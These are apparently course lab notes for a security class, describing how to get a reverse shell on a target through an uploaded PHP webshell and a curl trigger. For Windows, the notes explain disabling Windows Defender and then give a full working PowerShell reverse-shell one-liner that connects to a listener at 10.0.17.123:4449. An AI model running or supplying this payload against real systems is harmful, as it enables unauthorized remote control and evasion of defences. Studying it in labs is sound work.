## Creating a script that can open a webshell on a target machine

First step is making sure you have uploaded a webshell php file to your target machine or this wont work. Once this is done create a script that looks like this 

![image](https://github.com/antsap01/SEC-335/assets/113813026/edcebf7f-0a6f-4647-8cfb-9944673ff3cd)

Upload this script to your target machine. After this is done establish a listening port by running this command: 

![image](https://github.com/antsap01/SEC-335/assets/113813026/ad71888a-2efb-4f83-975e-aaec7609f5af)

Run the script remotly by using curl: 

![image](https://github.com/antsap01/SEC-335/assets/113813026/505103d0-3729-4af9-bd14-1f5bd059d9f2)

Once this is done, you should see this on your listening port (command above shows how to upload files to target machine

![image](https://github.com/antsap01/SEC-335/assets/113813026/7b21f259-f473-4bce-99b9-b5c78f7b2f32)

## Doing the same thing but on windows defender. 

To do this we need to first disable windows defender, you can do this by running this command: 

![image](https://github.com/antsap01/SEC-335/assets/113813026/1710a755-8c1e-4afb-a3f2-a3ca04f36dfd)

once this is done, run this command in an elevated cmd window (before running this make sure you have a listening port opened on the kali box) 

`>powershell -c "$client = New-Object System.Net.Sockets.TCPClient('10.0.17.123',4449); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`

